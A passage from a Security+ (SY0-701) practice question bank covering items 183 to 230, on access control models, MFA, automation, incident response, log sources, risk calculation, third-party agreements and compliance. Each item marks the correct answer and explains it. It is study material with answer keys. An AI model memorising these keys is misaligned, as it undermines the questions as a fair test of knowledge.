**Explanation:** Mandatory access control compares the label on each resource with the clearance of each user, and only the administrator or security office can change them, so owners cannot share files at their own discretion. Discretionary access control is the model in which the owner decides who gets access, which is exactly what this agency prevents.

Video: [Access Controls](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/access-controls-sy0-701/) (SY0-701 stand-in)

### 183. Objective 4.5: Access Controls

An administrator configures the company's expense application so that its submission form accepts entries only from the company's managed browser. The setting applies to every user, whatever their role or department. Which access control model does this setting use?

- A. Discretionary access control
- B. Mandatory access control
- C. Rule-based access control **(correct)**
- D. Role-based access control

**Explanation:** Rule-based access control applies conditions that an administrator sets on a resource, such as which browser may use a form, to everyone who tries to reach it. Role-based access control grants permissions according to job function, and this setting ignores the user's role entirely.

Video: [Access Controls](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/access-controls-sy0-701/) (SY0-701 stand-in)

### 184. Objective 4.5: Access Controls

A school district lets teachers open the online grade book only between 6 a.m. and 8 p.m. on school days. A teacher who tries to sign in at 11 p.m. is denied, although the same credentials work the next morning. Which access control model is the district using?

- A. Discretionary access control
- B. Mandatory access control
- C. Role-based access control
- D. Time-based access control **(correct)**

**Explanation:** Time-based access control allows or denies access according to the time of day, and organizations in several regions must account for each user's time zone. Role-based access control explains why teachers can open the grade book at all, but not why a teacher with valid credentials is refused at night.

Video: [Access Controls](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/access-controls-sy0-701/) (SY0-701 stand-in)

### 185. Objective 4.5: Multifactor Authentication

Engineers who work in a secure lab may not bring phones inside, and the lab has no cellular coverage. The company wants them to enter a one-time password as a second factor when they sign in to lab workstations. Which MFA method fits these limits?

- A. One-time passwords sent by text message
- B. A fingerprint reader on each workstation
- C. A hard token issued to each engineer **(correct)**
- D. A soft token app on each engineer's phone

**Explanation:** A hard token is a small device that generates one-time passwords on its own, so it works without a phone or a network connection. A soft token generates the same kind of code, but it runs as an app on a phone, which engineers cannot bring into the lab.

Video: [Multifactor Authentication](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/multifactor-authentication-sy0-701/) (SY0-701 stand-in)

### 186. Objective 4.5: Multifactor Authentication

Audit logs show that warehouse supervisors lend their hardware tokens to coworkers who forget their own, so sign-ins cannot be tied to the person who made them. Management wants a second factor that cannot be handed to someone else. Which factor should the company adopt?

- A. Biometrics, such as a fingerprint scan **(correct)**
- B. A longer PIN entered with the token
- C. One-time passwords sent by text message
- D. A soft token app on a company phone

**Explanation:** Biometrics measure a physical characteristic of the user, so the factor cannot be lent the way a token, a phone, or a code can. A soft token app on a company phone has the same weakness as the hardware tokens, because a supervisor can hand over the phone or read the code to a coworker.

Video: [Multifactor Authentication](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/multifactor-authentication-sy0-701/) (SY0-701 stand-in)

### 187. Objective 4.5: Password Security

Attackers stole a password list from an online shopping site and then signed in to an employee's corporate webmail with the same email address and password. The employee uses that one password everywhere because many passwords are hard to remember. Which practice would have prevented this sign-in?

- A. Complexity rules requiring symbols and numbers
- B. Mandatory password expiration every 90 days
- C. A unique password for each site, kept in a password manager **(correct)**
- D. A minimum password length of 12 characters

**Explanation:** Using a different password for every account means a password stolen from one site does not work anywhere else, and a password manager makes that practical by generating and storing long, random passwords. Expiration and complexity rules do not stop reuse, because the employee can set the same new password on both sites.

Video: [Password Security](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/password-security-sy0-701/) (SY0-701 stand-in)

### 188. Objective 4.5: Password Security

Every IT administrator at a company holds domain administrator rights at all times, so a phished administrator password gives an attacker full control. The security team wants to remove standing privileges without blocking legitimate maintenance. Which approach meets this goal?

- A. Move all administrators to one shared account with a long, complex password
- B. Shorten the administrator password expiration from 90 days to 30 days
- C. Give each administrator a second account that keeps permanent domain rights
- D. Grant administrator rights on approved request and remove them when the task ends **(correct)**

**Explanation:** Granting elevated rights only when an approved task needs them, and removing them automatically afterward, is the JIT permissions practice of privileged access management, so a stolen password has no administrator rights attached most of the time. A second account with permanent domain rights separates daily work from administration, but its password still unlocks full control whenever it is stolen.

Video: [Password Security](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/password-security-sy0-701/) (SY0-701 stand-in)

### 189. Objective 4.6: Scripting and Automation

When HR marks a new hire as active, a script creates the person's directory account, adds it to the department's groups, and sets up a mailbox and home folder before the first day. Which automation use case does this script represent?

- A. Ticket management
- B. Resource provisioning
- C. User provisioning **(correct)**
- D. Continuous deployment

**Explanation:** User provisioning automates creating accounts and assigning group memberships and resources for a person, so every new hire gets the same correct access on time. Resource provisioning creates infrastructure such as servers, storage, and network controls, not access for an individual user.

Video: [Scripting and Automation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/scripting-and-automation-sy0-701/) (SY0-701 stand-in)

### 190. Objective 4.6: Scripting and Automation

A company's cloud application adds web servers automatically during busy periods. The same automation applies the standard firewall rules and installs the monitoring agent on each new server before it receives traffic. Which automation use case is this?

- A. Resource provisioning **(correct)**
- B. User provisioning
- C. Anomaly detection
- D. Ticket management

**Explanation:** Resource provisioning uses automation to create and configure infrastructure, and building the security controls into that step lets the environment scale without leaving new servers unprotected. User provisioning sets up accounts and access for people, not servers and their firewall rules.

Video: [Scripting and Automation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/scripting-and-automation-sy0-701/) (SY0-701 stand-in)

### 191. Objective 4.6: Scripting and Automation

A cleanup script deletes old log files from file servers each night. Before it deletes anything, it confirms that the target path is inside the approved log folder, and it stops with an alert if a run would remove more than 500 files. Which automation consideration do these checks address?

- A. Complexity
- B. Deployment
- C. Financial
- D. Guardrails **(correct)**

**Explanation:** Guardrails are automated checks that validate input and block harmful actions, such as a script deleting far more than it should because of a bad path. Complexity is the concern that automation touching many systems needs careful testing, and these checks limit damage rather than reduce complexity.

Video: [Scripting and Automation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/scripting-and-automation-sy0-701/) (SY0-701 stand-in)

### 192. Objective 4.6: Scripting and Automation

A SOC wants every high-severity SIEM alert to open a case in the service desk system automatically, assign it to the correct team, and page the on-call analyst if nobody responds within 15 minutes. Which automation use case does this describe?

- A. Continuous integration
- B. Resource provisioning
- C. User provisioning
- D. Ticket management **(correct)**

**Explanation:** Ticket management automation creates, routes, and escalates service desk tickets without manual triage, so serious alerts reach the right team quickly. User provisioning automates account creation for people and does not handle alerts or escalation.

Video: [Scripting and Automation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/scripting-and-automation-sy0-701/) (SY0-701 stand-in)

### 193. Objective 4.6: Scripting and Automation

Developers merge code changes several times a day, and the security team wants flawed code caught before it reaches production without slowing every release with manual reviews. Where should the team add automated security tests?

- A. In the CI/CD pipeline, failing any build that does not pass **(correct)**
- B. In a monthly vulnerability scan of the production servers
- C. In the change advisory board's weekly review meeting
- D. In a quarterly penetration test of the production systems

**Explanation:** Continuous integration and continuous deployment pipelines build and test every change automatically, so security tests there catch flaws on each merge and stop them before deployment. A quarterly penetration test finds problems long after flawed code is already running in production.

Video: [Scripting and Automation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/scripting-and-automation-sy0-701/) (SY0-701 stand-in)

### 194. Objective 4.6: Scripting and Automation

An analyst proposes one script that removes a departing employee's access in the directory, VPN, email, payroll, and six cloud applications, each through its own API. Her manager approves it only after extensive testing and a plan to update the script whenever any of those systems changes. Which automation consideration is the manager addressing?

- A. Complexity **(correct)**
- B. Financial
- C. Enforcing baselines
- D. Guardrails

**Explanation:** Automation that interacts with many systems is complex, so it needs thorough testing and ongoing updates when any connected system changes, or it can fail in ways that are hard to see. Guardrails are checks built into a script to block harmful actions; they do not address how many systems the script depends on.

Video: [Scripting and Automation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/scripting-and-automation-sy0-701/) (SY0-701 stand-in)

### 195. Objective 4.7: Incident Response

EDR alerts show a workstation beaconing to a known command-and-control server and attempting SMB connections to other hosts. Investigators want the system's running state kept for analysis. What should the responder do next?

- A. Reimage the workstation from a known-good operating system image
- B. Power off the workstation to stop the malware from running
- C. Keep monitoring the workstation to learn more about the attacker
- D. Isolate the workstation from the network and leave it powered on **(correct)**

**Explanation:** Containment stops an active attack from spreading, and network isolation cuts the workstation off from other hosts and from the attacker while its memory and running processes stay available to investigators. Powering off the workstation also stops the malware, but it destroys the running state the investigators asked to keep.

Video: [Incident Response](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-response-sy0-701/) (SY0-701 stand-in)

### 196. Objective 4.7: Incident Response

A company's web server was compromised, and the response team has found how the attacker got in. It has removed the attacker's web shell and the administrator account the attacker created. What else must the team do before returning the server to production to keep the same attacker from getting back in?

- A. Reset the passwords of all customer accounts
- B. Patch the weakness the attacker used to get in **(correct)**
- C. Restore the server from its most recent backup
- D. Block the attacker's IP address at the firewall

**Explanation:** Eradication includes fixing the vulnerability the attacker exploited; if it stays open, the attacker can repeat the same attack once the server is back online. Blocking the attacker's IP address helps briefly, but attackers can switch addresses easily, and the flaw would still be exposed to anyone.

Video: [Incident Response](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-response-sy0-701/) (SY0-701 stand-in)

### 197. Objective 4.7: Incident Response

Two weeks after a phishing incident was resolved, the response team meets to review the timeline, discuss which early warning signs its monitoring missed, and decide what to change in the incident response plan. Which part of the process is this?

- A. Lessons learned **(correct)**
- B. Tabletop exercise
- C. Identification
- D. Threat hunting

**Explanation:** Lessons learned is the post-incident step where the team reviews what happened and how well the response worked, then updates its plans and monitoring. A tabletop exercise is a discussion of a hypothetical scenario held to test a plan, while this meeting reviews a real incident that has already ended.

Video: [Incident Response](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-response-sy0-701/) (SY0-701 stand-in)

### 198. Objective 4.7: Incident Planning

A company has written a new incident response plan. Its leaders want department heads to talk through their decisions for a data breach scenario in a single afternoon, without touching production systems or sending any test attacks. Which testing approach fits?

- A. Simulation
- B. Tabletop exercise **(correct)**
- C. Penetration test
- D. Failover test

**Explanation:** A tabletop exercise is a discussion-based walkthrough in which participants describe how they would respond to a scenario, so it tests the plan cheaply without affecting systems. A simulation carries out the test, for example by sending phishing messages or attempting data exfiltration, which these leaders want to avoid.

Video: [Incident Planning](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-planning-sy0-701/) (SY0-701 stand-in)

### 199. Objective 4.7: Incident Planning

After an incident is contained, analysts trace the attacker's steps through VPN logs and files left on a server. They conclude that a phishing email harvested a user's VPN password and that the VPN did not require MFA, and they report both as contributing factors. Which activity are the analysts performing?

- A. E-discovery
- B. Threat hunting
- C. Root cause analysis **(correct)**
- D. Tabletop exercise

**Explanation:** Root cause analysis works out how an incident happened, using logs and artifacts the attacker left behind, and it often finds more than one cause, including human factors such as phishing. Threat hunting searches proactively for threats that have not been detected yet, while this team is explaining an incident it already knows about.

Video: [Incident Planning](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-planning-sy0-701/) (SY0-701 stand-in)

### 200. Objective 4.7: Incident Planning

A government advisory describes a new technique attackers are using against regional hospitals. Although no security tool has raised an alert, a hospital's analysts search the past 90 days of DNS and endpoint logs for signs of that technique. What are the analysts doing?

- A. Penetration testing
- B. Root cause analysis
- C. Threat hunting **(correct)**
- D. Vulnerability scanning

**Explanation:** Threat hunting is a proactive search for attackers who may already be inside, often guided by intelligence such as an external advisory, instead of waiting for alerts. Root cause analysis explains how a known incident happened, but here no incident has been identified yet.

Video: [Incident Planning](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-planning-sy0-701/) (SY0-701 stand-in)

### 201. Objective 4.7: Digital Forensics

An investigator seizes a laptop and seals it in a numbered evidence bag. Each time the laptop moves to the forensic lab, to storage, or to outside counsel, the person receiving it signs a log with the date, time, and purpose. Which forensic practice is this?

- A. E-discovery
- B. Chain of custody **(correct)**
- C. Legal hold
- D. Order of volatility

**Explanation:** Chain of custody documents everyone who handled the evidence and when, which shows a court that it was controlled and not tampered with between collection and trial. A legal hold instructs an organization to keep specified data from being deleted, but it does not track who handled a seized item.

Video: [Digital Forensics](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/digital-forensics-sy0-701/) (SY0-701 stand-in)

### 202. Objective 4.8: Log Data

Several employees reported a phishing email that linked to a site at one external IP address. An analyst needs to find out which internal hosts tried to connect to that address and whether each connection was allowed or blocked. Which source should the analyst check first?

- A. Email header metadata
- B. Perimeter firewall logs **(correct)**
- C. Vulnerability scan reports
- D. Mail server application logs

**Explanation:** Firewall logs record the source and destination addresses, ports, and disposition of each flow, so they show which internal hosts reached for the phishing site and whether the firewall allowed or blocked them. Mail server application logs show who received the message, not who later connected to the site it linked to.

Video: [Log Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/log-data-sy0-701/) (SY0-701 stand-in)

### 203. Objective 4.8: Log Data

The antivirus service on a file server stopped at 2:14 a.m., and administrators never disable it. An analyst wants to know which account stopped the service and whether that account had failed sign-ins earlier in the night. Which data source is most useful?

- A. The file server's operating system logs **(correct)**
- B. NetFlow records for the server's subnet
- C. The weekly vulnerability scan report
- D. A packet capture from the core switch

**Explanation:** Operating system logs on the server record security events such as services being stopped, account sign-ins, and failed authentication attempts, so they tie the change to an account. NetFlow records show which hosts exchanged traffic and how much, but they contain nothing about accounts or services on the server.

Video: [Log Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/log-data-sy0-701/) (SY0-701 stand-in)

### 204. Objective 4.8: Log Data

An employee finds a photo of a restricted lab's whiteboard, covered in network diagrams, in a folder that all staff can open. Security wants to learn which phone model took the picture, when, and at what GPS coordinates. Which source provides these details?

- A. Wireless network logs
- B. Badge reader access logs
- C. The image file's metadata **(correct)**
- D. The shared folder's access log

**Explanation:** Image files carry metadata that can record the device that took the picture, the date and time, and the GPS location. The shared folder's access log can show which account saved the file there, but not which phone took the photo or where it was taken.

Video: [Log Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/log-data-sy0-701/) (SY0-701 stand-in)

### 205. Objective 4.8: Log Data

An IDS alert shows that a server sent data to an external host over an unusual port for ten minutes. The company's monitoring tools retain traffic data at the internet edge, and the analyst needs to see exactly which commands and data were sent during that session. Which source provides this?

- A. The IDS log entry
- B. NetFlow records
- C. A full packet capture **(correct)**
- D. Firewall logs

**Explanation:** A packet capture records the full contents of each packet, so the analyst can reconstruct the commands and data exchanged. NetFlow records summarize who talked to whom, when, and how much, but they do not keep the payload.

Video: [Log Data](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/log-data-sy0-701/) (SY0-701 stand-in)

### 206. Objective 4.8: Vulnerability Scanning

An attacker compromised a file server that the IT team had forgotten was still running. During the investigation, the analyst wants to know whether the server had been flagged before the breach for running an unsupported operating system or other critical weaknesses. Which data source should the analyst review?

- A. Firewall logs from the breach
- B. Packet captures from the breach
- C. Earlier vulnerability scan reports **(correct)**
- D. The SOC dashboard's current view

**Explanation:** Vulnerability scan reports list the weaknesses a scanner found on each system, such as an unsupported operating system or a critical flaw, so earlier reports show what was exposed before the attack. Packet captures show the traffic during the breach, not the condition of the server beforehand.

Video: [Vulnerability Scanning](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-scanning-sy0-701/) (SY0-701 stand-in)

### 207. Objective 4.8: Security Monitoring

During a three-week investigation, the lead investigator wants a summary of each day's VPN sign-ins for three suspect accounts delivered to her inbox every morning, without anyone running queries by hand. What should the SIEM administrator set up?

- A. A dashboard showing live activity
- B. An alert for each failed sign-in
- C. A scheduled automated report **(correct)**
- D. A packet capture of VPN traffic

**Explanation:** Automated reports run on a schedule against the SIEM's stored data and deliver results to the people who need them, which fits a daily summary sent by email. A dashboard gives an at-a-glance view of current activity to someone watching it, but it does not deliver a daily history to the investigator's inbox.

Video: [Security Monitoring](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-monitoring-sy0-701/) (SY0-701 stand-in)

## Domain 5: Program Management & Oversight

### 208. Objective 5.1: Security Standards

A company's information security policy states that confidential data must be protected wherever it is stored or sent. A second document requires AES-256 on laptops and backup media and TLS 1.2 or later for all web traffic. What type of governance artifact is the second document?

- A. A standard **(correct)**
- B. A plan
- C. A guideline
- D. A procedure

**Explanation:** A standard sets specific, mandatory requirements, such as approved algorithms and protocol versions, that put a broader policy into effect. A guideline offers recommendations that staff may adapt, but this document requires the settings rather than suggesting them.

Video: [Security Standards](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-standards-sy0-701/) (SY0-701 stand-in)

### 209. Objective 5.1: Security Procedures

When an employee leaves, the help desk follows a document that lists, in order, how to disable the person's accounts, recover the laptop and badge, and hand the mailbox over to the manager. What type of artifact is this document?

- A. A policy
- B. A guideline
- C. A standard
- D. A procedure **(correct)**

**Explanation:** A procedure gives ordered, step-by-step instructions for completing a specific task, so every technician handles a departure the same way. A policy states what the organization requires and why, but it does not walk staff through each action in sequence.

Video: [Security Procedures](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-procedures-sy0-701/) (SY0-701 stand-in)

### 210. Objective 5.1: Security Policies

A fire destroys a company's primary data center. The IT team turns to a document that describes how to bring systems up at the alternate site, restore databases from backups, and reload applications in priority order. Which document is the team using?

- A. Acceptable use policy
- B. Disaster recovery plan **(correct)**
- C. Business continuity plan
- D. Incident response policy

**Explanation:** A disaster recovery plan covers recovering technology after a major disruption, including the alternate site, data restoration, and the order in which applications come back. A business continuity plan focuses on keeping essential business functions running during the outage, often through manual workarounds, rather than on rebuilding the systems.

Video: [Security Policies](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-policies-sy0-701/) (SY0-701 stand-in)

### 211. Objective 5.1: Security Policies

An employee installs cryptocurrency mining software on a company laptop and leaves it running overnight on the corporate network. Which policy most directly forbids this activity?

- A. Access control policy
- B. Bring your own device policy
- C. Acceptable use policy **(correct)**
- D. Data disposal policy

**Explanation:** An acceptable use policy defines what employees may and may not do with company computers, networks, and other technology, and it gives the company grounds for discipline when it is broken. A bring your own device policy governs personally owned devices used for work, and this laptop belongs to the company.

Video: [Security Policies](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-policies-sy0-701/) (SY0-701 stand-in)

### 212. Objective 5.1: Penetration Testing

A software company publishes a web page telling outside security researchers how to report flaws in its products, which testing activities are allowed, and that it will not take legal action over good-faith reports. It offers no payment for findings. What has the company published?

- A. A vulnerability disclosure policy **(correct)**
- B. A privacy policy
- C. An acceptable use policy
- D. A bug bounty program

**Explanation:** A vulnerability disclosure policy tells outside researchers how to report flaws, what testing is in bounds, and how the company will respond, which encourages responsible disclosure. A bug bounty program also accepts reports from researchers, but it pays rewards for valid findings, and this company offers none.

Video: [Penetration Testing](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-testing-sy0-701/) (SY0-701 stand-in)

### 213. Objective 5.1: Securing Wireless and Mobile

Sales staff want to read company email on their personal phones. Before allowing it, the company decides that each phone must be enrolled in its MDM platform, keep work data in a separate managed container, and allow that container to be wiped remotely. Which policy should document these conditions?

- A. Bring your own device policy **(correct)**
- B. Data disposal policy
- C. Acceptable use policy
- D. Access control policy

**Explanation:** A bring your own device policy sets the conditions under which employee-owned devices may reach company data, such as MDM enrollment, separation of work data, and remote wipe. An acceptable use policy defines permitted use of company technology in general, and it does not set the enrollment requirements for employees' own phones.

Video: [Securing Wireless and Mobile](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/securing-wireless-and-mobile-sy0-701/) (SY0-701 stand-in)

### 214. Objective 5.1: Asset Management

A company replaces 300 laptops. A policy requires that every drive removed from them be shredded by an approved vendor, which must return a certificate of destruction listing each drive's serial number. Which type of policy contains this requirement?

- A. Bring your own device policy
- B. Acceptable use policy
- C. Data classification and retention policy
- D. Data disposal policy **(correct)**

**Explanation:** A data disposal policy defines how media and data are destroyed at the end of their life, including approved methods and proof such as a certificate of destruction. A data classification and retention policy decides how data is labeled and how long it must be kept, not how a drive is destroyed afterward.

Video: [Asset Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/) (SY0-701 stand-in)

### 215. Objective 5.2: Risk Analysis

A company estimates that each ransomware outbreak on its file servers would cost $120,000 in recovery work and lost sales. It expects one such outbreak every five years. What is the annualized loss expectancy?

- A. $120,000
- B. $24,000 **(correct)**
- C. $12,000
- D. $600,000

**Explanation:** The single loss expectancy is $120,000, and one outbreak every five years gives an annualized rate of occurrence of 0.2, so the ALE is $120,000 times 0.2, or $24,000. Multiplying by five instead produces $600,000, which treats the five-year interval as five outbreaks a year.

Video: [Risk Analysis](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-analysis-sy0-701/) (SY0-701 stand-in)

### 216. Objective 5.2: Risk Analysis

Without a new email filtering service, a company's annualized loss expectancy from phishing is $80,000. With the service, it falls to $20,000. The service costs $45,000 per year. Is the service financially justified?

- A. Yes, because any control that lowers the ALE is worth its cost
- B. No, because a control's cost should be compared with the SLE instead
- C. No, because its yearly cost is higher than the remaining $20,000 ALE
- D. Yes, because it cuts expected yearly losses by more than it costs **(correct)**

**Explanation:** The service reduces the ALE by $60,000 a year and costs $45,000, so it prevents $15,000 more in expected losses than it costs each year. Comparing the cost with the remaining $20,000 ALE ignores the losses the service prevents; the test is whether the reduction exceeds the cost.

Video: [Risk Analysis](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-analysis-sy0-701/) (SY0-701 stand-in)

### 217. Objective 5.2: Risk Analysis

Each entry in a company's risk register names one manager who is accountable for deciding how that risk is treated and for reporting its status at every review. What is this manager's role?

- A. Risk analyst
- B. Risk owner **(correct)**
- C. Change advisory board member
- D. Data custodian

**Explanation:** A risk owner is the person accountable for a specific risk, including choosing its treatment and keeping its status current in the risk register. A risk analyst rates likelihood and impact and may recommend treatments, but the decision and the accountability for it belong to the owner.

Video: [Risk Analysis](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-analysis-sy0-701/) (SY0-701 stand-in)

### 218. Objective 5.2: Risk Management Strategies

A company plans to open an office in a country whose laws would require it to hand over its encryption keys to the government on request. After reviewing the risk assessment, leadership cancels the expansion. Which risk treatment did leadership choose?

- A. Accepting the risk
- B. Mitigating the risk
- C. Avoiding the risk **(correct)**
- D. Transferring the risk

**Explanation:** Avoiding a risk means not doing the activity that creates it, so canceling the expansion removes the key-disclosure risk entirely. Mitigating the risk would keep the office and add controls to reduce the exposure, but here the company stopped the activity instead.

Video: [Risk Management Strategies](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-management-strategies-sy0-701/) (SY0-701 stand-in)

### 219. Objective 5.2: Business Impact Analysis

Before writing its continuity plans, a hospital asks each department which of its processes are most critical, how long each could be unavailable before patient care suffers, and what an outage would cost per day. Which activity is the hospital performing?

- A. Business impact analysis **(correct)**
- B. Gap analysis
- C. Tabletop exercise
- D. Penetration testing

**Explanation:** A business impact analysis identifies critical business processes and measures the operational and financial effect of losing them, which sets recovery priorities for continuity planning. A tabletop exercise walks a team through an existing plan in discussion; it tests a plan rather than gathering the impact data a plan is built on.

Video: [Business Impact Analysis](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/business-impact-analysis-sy0-701/) (SY0-701 stand-in)

### 220. Objective 5.2: Risk Management

A newly formed risk team starts by listing the company's critical systems and data stores, recording the business stakeholder responsible for each, and noting internal and external threats that could affect them. Nothing has been scored yet. Which phase of risk management is the team in?

- A. Quantitative risk analysis
- B. Qualitative risk analysis
- C. Risk identification **(correct)**
- D. Risk treatment

**Explanation:** Risk identification comes first: the team finds its assets, assigns stakeholder ownership, and lists the threats that could affect them before anything is rated. Qualitative risk analysis would rate each risk's likelihood and impact, which the team has not started yet.

Video: [Risk Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-management-sy0-701/) (SY0-701 stand-in)

### 221. Objective 5.2: Risk Management Strategies

Every quarter, the security team presents the top entries in the risk register to the executive committee, showing how each risk has changed since the last review and which treatments still need funding. The committee then approves or redirects the work. What does this practice provide?

- A. A business impact analysis
- B. A qualitative risk assessment
- C. A risk appetite statement
- D. Management oversight of risk **(correct)**

**Explanation:** Management oversight means leadership regularly reviews risk information and directs decisions such as funding and priorities, which keeps the risk register in front of the people accountable for it. A risk appetite statement sets how much risk the organization is willing to accept, and it guides these reviews rather than being the review itself.

Video: [Risk Management Strategies](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-management-strategies-sy0-701/) (SY0-701 stand-in)

### 222. Objective 5.3: Third-party Risk Assessment

Before choosing a managed security provider, a company reviews each candidate's financial statements, confirms its claimed certifications with the issuing bodies, runs background checks on the staff who would access its network, and interviews current customers. What is the company performing?

- A. A right-to-audit review
- B. Vendor monitoring
- C. Due diligence **(correct)**
- D. A penetration test

**Explanation:** Due diligence is the investigation done before selecting a vendor, verifying its claims, finances, and people so the decision rests on facts. Vendor monitoring is the ongoing review that continues after the contract is signed, and this company has not chosen a provider yet.

Video: [Third-party Risk Assessment](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/third-party-risk-assessment-sy0-701/) (SY0-701 stand-in)

### 223. Objective 5.3: Third-party Risk Assessment

Two years into a contract, a company's vendor management team reviews its payroll provider's latest security assessment results, checks news reports for breaches at the provider, and tracks the provider's financial health each quarter. Which third-party risk activity is this?

- A. Rules of engagement
- B. Due diligence
- C. Vendor selection
- D. Vendor monitoring **(correct)**

**Explanation:** Vendor monitoring continues for the life of the relationship, tracking the vendor's security posture, financial stability, and reputation so new risks are caught early. Due diligence is the investigation done before a vendor is selected, while this review happens two years after the contract began.

Video: [Third-party Risk Assessment](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/third-party-risk-assessment-sy0-701/) (SY0-701 stand-in)

### 224. Objective 5.3: Penetration Testing

During an authorized test of a clinic's network, an outside tester finds a file share containing patient records. The tester needs to know whether to copy a sample as evidence or only record the file path. Which document should answer this question?

- A. Memorandum of understanding
- B. Master services agreement
- C. Service-level agreement
- D. Rules of engagement **(correct)**

**Explanation:** The rules of engagement define how a test is run, including scope, timing, and how testers handle sensitive data they discover, so the tester follows what the client approved in advance. A master services agreement sets the overall legal and payment terms between the two companies, not the handling steps for a single test.

Video: [Penetration Testing](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-testing-sy0-701/) (SY0-701 stand-in)

### 225. Objective 5.3: Third-party Risk Assessment

A company suspects that its offsite backup vendor stopped encrypting stored backups as promised, but the vendor refuses to share evidence or allow an inspection. Which contract clause would have entitled the company to verify the vendor's controls?

- A. Indemnification clause
- B. Termination clause
- C. Right-to-audit clause **(correct)**
- D. Confidentiality clause

**Explanation:** A right-to-audit clause gives the customer contractual permission to examine the vendor's controls and records, directly or through an auditor, so refusing an inspection would breach the contract. A confidentiality clause limits what each party may disclose to others; it does not entitle the customer to inspect the vendor's systems.

Video: [Third-party Risk Assessment](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/third-party-risk-assessment-sy0-701/) (SY0-701 stand-in)

### 226. Objective 5.3: Agreement Types

A company already has a master services agreement with a consulting firm. For a new firewall migration, the two sign a short document listing the deliverables, the sites involved, the schedule, and how completion will be accepted. What is this short document?

- A. Service-level agreement
- B. Non-disclosure agreement
- C. Statement of work **(correct)**
- D. Memorandum of agreement

**Explanation:** A statement of work, also called a work order, defines the specific tasks, deliverables, location, and schedule for one project under the broader terms of the master services agreement. A service-level agreement sets ongoing performance measures such as uptime and response times, not the deliverables of a one-time project.

Video: [Agreement Types](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/agreement-types-sy0-701/) (SY0-701 stand-in)

### 227. Objective 5.3: Agreement Types

During a vendor evaluation, a bank wants to share its network diagrams and recent security findings with two shortlisted firms. Before sending anything, it needs each firm to promise in a binding contract not to reveal what it sees. Which agreement should each firm sign?

- A. Statement of work
- B. Memorandum of understanding
- C. Non-disclosure agreement **(correct)**
- D. Service-level agreement

**Explanation:** A non-disclosure agreement is a legally binding promise to keep shared information confidential, which protects the bank's diagrams and findings during the evaluation. A memorandum of understanding records broad shared intentions, but it is generally not a binding contract, so it would not give the bank enforceable protection.

Video: [Agreement Types](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/agreement-types-sy0-701/) (SY0-701 stand-in)

### 228. Objective 5.4: Compliance

A retail chain's agreement with its payment processor requires the processor to pass an annual independent security audit. The processor fails this year's audit, and the retailer invokes a termination clause in the agreement to end the relationship early and claim damages. Which type of non-compliance consequence is the retailer enforcing?

- A. Sanctions
- B. Reputational
- C. Loss of license
- D. Contractual **(correct)**

**Explanation:** This is a contractual consequence: the processor broke a term of its agreement, and the retailer is using the remedies the contract provides. Loss of license comes from a regulator or governing body withdrawing permission to operate, and here a private customer is acting under a contract.

Video: [Compliance](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/compliance-sy0-701/) (SY0-701 stand-in)

### 229. Objective 5.4: Compliance

Each year, a public company's chief executive and chief financial officer sign a formal statement to regulators declaring that the company's internal controls over financial reporting are in place and effective. Which compliance monitoring activity is this?

- A. Attestation **(correct)**
- B. Legal hold
- C. Due diligence
- D. Gap analysis

**Explanation:** An attestation is a formal statement by an accountable person, usually a senior executive, that the organization meets a compliance requirement, and it makes that person answerable for the claim. Due diligence is the investigation that supports sound decisions, such as checking a vendor before signing, and it does not declare the company's compliance to anyone.

Video: [Compliance](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/compliance-sy0-701/) (SY0-701 stand-in)

### 230. Objective 5.4: Privacy

A dental clinic sends its patients' names and email addresses to an outside service that emails appointment reminders on the clinic's behalf. The service follows the clinic's instructions and may not use the data for any other purpose. What is the service's role under privacy law?

- A. Data owner
- B. Data processor **(correct)**
- C. Data subject
- D. Data controller

